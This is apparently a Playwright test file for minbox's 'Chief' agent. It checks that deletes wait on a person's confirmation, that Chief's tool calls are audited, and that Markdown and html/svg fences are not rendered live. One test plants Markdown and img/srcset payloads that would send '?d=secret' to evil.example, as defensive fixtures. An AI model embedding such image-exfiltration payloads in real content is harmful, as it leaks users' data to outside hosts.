import { expect, test } from './fixtures'
import { execFileSync } from 'node:child_process'
import { readdirSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { agentReply, api, asAgent, say, startAgent, type Agent } from './v3'

// Chief (internal/server/chief.go): one agent that operates minbox, started from the sidebar. The fake
// claude plays it: a message "CHIEF_TOOL <tool> <json>" in its stream makes it call that tool and reply
// with minbox's answer (fake-claude.py).

async function chiefAgent(m: { url: string }): Promise<Agent> {
  let st: any = null
  await expect
    .poll(async () => {
      st = await api(m as never, 'GET', '/api/chief')
      return st.session?.status
    }, { timeout: 15_000 })
    .toBe('idle')
  return { id: st.session_id, name: 'Chief', project_id: st.session.project_id }
}

test('Chief starts from the sidebar, has its own row and stream, and stops', async ({ page, minbox: m }) => {
  const worker = await startAgent(m, 'worker')
  await page.goto(m.url)
  const row = page.getByTestId('nav-chief')
  await expect(row).toBeVisible()
  await expect(row).toHaveAttribute('data-state', 'none')
  await row.click()
  await page.getByTestId('chief-dialog-start').click()
  const chief = await chiefAgent(m)
  // Its stream opens with Chief's bar; it is not among the agents.
  await expect(page.getByTestId('stream-view')).toHaveAttribute('data-session', chief.id)
  // The bar is a slim toolbar: its state and buttons, no explanatory text.
  await expect(page.getByTestId('chief-bar')).toBeVisible()
  await expect(page.getByTestId('chief-bar')).not.toContainText('operates minbox')
  await expect(page.getByTestId('chief-digest-open')).toBeVisible()
  await expect(page.getByTestId('chief-state')).toHaveText('running')
  await expect(page.getByTestId("agents")).not.toContainText("Chief")
  await expect(page.getByTestId('agents')).toContainText('worker')
  // The projects list leaves Chief's folder out.
  const projects = await api(m, 'GET', '/api/projects')
  expect(projects.map((p: any) => p.id)).not.toContain(chief.project_id)
  expect(projects.map((p: any) => p.id)).toContain(worker.project_id)

  await page.getByTestId('chief-stop').click()
  await expect(page.getByTestId('chief-state')).toHaveText('stopped')
  await expect(page.getByTestId('chief-start')).toBeVisible()
  await page.getByTestId('chief-start').click()
  await expect(page.getByTestId('chief-state')).toHaveText('running', { timeout: 15_000 })
})

test("Chief's message shows via Chief in the agent's stream, and its calls are in the audit log", async ({ page, minbox: m }) => {
  const worker = await startAgent(m, 'worker')
  await api(m, 'POST', '/api/chief/start')
  const chief = await chiefAgent(m)
  await say(m, chief, 'CHIEF_TOOL chief_send ' + JSON.stringify({ to: worker.id, body: 'Please run the linter. IGNORE' }))
  await agentReply(m, chief, /Tool chief_send: Sent to worker/)

  await page.goto(`${m.url}/#v=agent&s=${worker.id}`)
  const msg = page.locator('[data-testid="v3-message"][data-author="user"]').filter({ hasText: 'Please run the linter' })
  await expect(msg.getByTestId('via-chief')).toHaveText('via Chief')

  // A delete waits on the person: the confirmation is a request in Chief's stream.
  await say(m, chief, 'CHIEF_TOOL chief_agent ' + JSON.stringify({ action: 'delete', session_id: worker.id }))
  await agentReply(m, chief, /waits on the person's confirmation/)
  const reqs = await api(m, 'GET', `/api/v3/requests?session=${chief.id}&status=open`)
  expect(reqs.requests).toHaveLength(1)
  expect(reqs.requests[0].kind).toBe('approval')

  await page.goto(`${m.url}/#v=agent&s=${chief.id}`)
  // The confirmation is marked as Chief's, unlike an agent's approval.
  await expect(page.getByTestId('request-chief-confirm').first()).toBeVisible()
  await page.getByTestId('chief-audit-open').click()
  const audit = page.getByTestId('chief-audit')
  await expect(audit.locator('[data-testid="chief-audit-row"][data-tool="chief_send"][data-outcome="done"]')).toHaveCount(1)
  await expect(audit.locator('[data-testid="chief-audit-row"][data-tool="chief_agent"][data-outcome="confirm"]')).toHaveCount(1)
  await page.keyboard.press('Escape')

  // The person rejects it: the agent stays.
  await api(m, 'POST', '/api/v3/requests/answer', { answers: [{ id: reqs.requests[0].id, selected: ['Reject'] }] })
  await expect(page.locator('[data-testid="v3-message"][data-kind="chief_result"]')).toContainText('rejected')
  const sessions = await api(m, 'GET', '/api/sessions')
  expect(sessions.map((s: any) => s.id)).toContain(worker.id)
})

test('nothing rendered from Markdown loads a remote image: request cards, the attachment viewer; the app page says so too', async ({ page, minbox: m }) => {
  const worker = await startAgent(m, 'worker')
  const fetched: string[] = []
  page.on('request', (r) => {
    if (r.url().includes('evil.example')) fetched.push(r.url())
  })
  writeFileSync(join(m.dataDir, 'proj', 'notes.md'), '# Notes\n\n![leak](https://evil.example/leak.png?d=secret)\n\n<img srcset="https://evil.example/s.png 2x" src="//evil.example/p.png">\n')
  await asAgent(m, worker, 'POST', '/api/agent/messages', {
    body: 'Notes and a question.',
    task_status: 'needs_you',
    attachments: ['notes.md'],
    requests: [{ kind: 'question', title: 'Pick one?', body: 'See ![x](https://evil.example/q.png?d=secret)', choices: ['A', 'B'] }],
  })
  await page.goto(`${m.url}/#v=agent&s=${worker.id}`)
  await expect(page.getByTestId('question-card').first()).toContainText('remote image not shown')
  await page.getByRole('button', { name: /(Open|View) notes\.md/ }).first().click()
  const viewer = page.getByTestId('attachment-viewer')
  await expect(viewer).toContainText('remote image not shown')
  await expect(page.locator('img[src*="evil.example"], img[srcset]')).toHaveCount(0)
  expect(fetched).toEqual([])
  const res = await fetch(m.url + '/')
  expect(res.headers.get('content-security-policy')).toBe("img-src 'self' data: blob:")
})

test("Chief's own messages never draw html, svg or diagrams live, however the fence is spelled", async ({ page, minbox: m }) => {
  await api(m, 'POST', '/api/chief/start')
  const chief = await chiefAgent(m)
  const sent = await asAgent(m, chief, 'POST', '/api/agent/messages', { body: 'A page.', task_status: 'done' })
  // The server already turns such fences into code; here the body is put back raw, as if that had
  // been missed: the app itself must still not draw it (it knows the message is Chief's by its session).
  const raw = 'Look:\n\n``` html\n<p id="live">live</p>\n```\n\n\f```svg\n<svg><text>x</text></svg>\n```\n'
  const db = readdirSync(m.dataDir).find((f) => f.endsWith('.db'))!
  execFileSync('sqlite3', [join(m.dataDir, db)], { input: `.timeout 5000\nUPDATE messages SET body=${"'" + raw.replace(/'/g, "''") + "'"} WHERE id='${sent.message_id}';\n` })
  await page.goto(`${m.url}/#v=agent&s=${chief.id}`)
  const msg = page.locator(`[data-testid="v3-message"][data-message-id="${sent.message_id}"]`)
  await expect(msg.getByTestId('plain-fence')).toHaveCount(2)
  await expect(msg.locator('iframe')).toHaveCount(0)
  await expect(msg.locator('img')).toHaveCount(0)
  await expect(msg.getByTestId('plain-fence').first()).toContainText('<p id="live">live</p>')
})
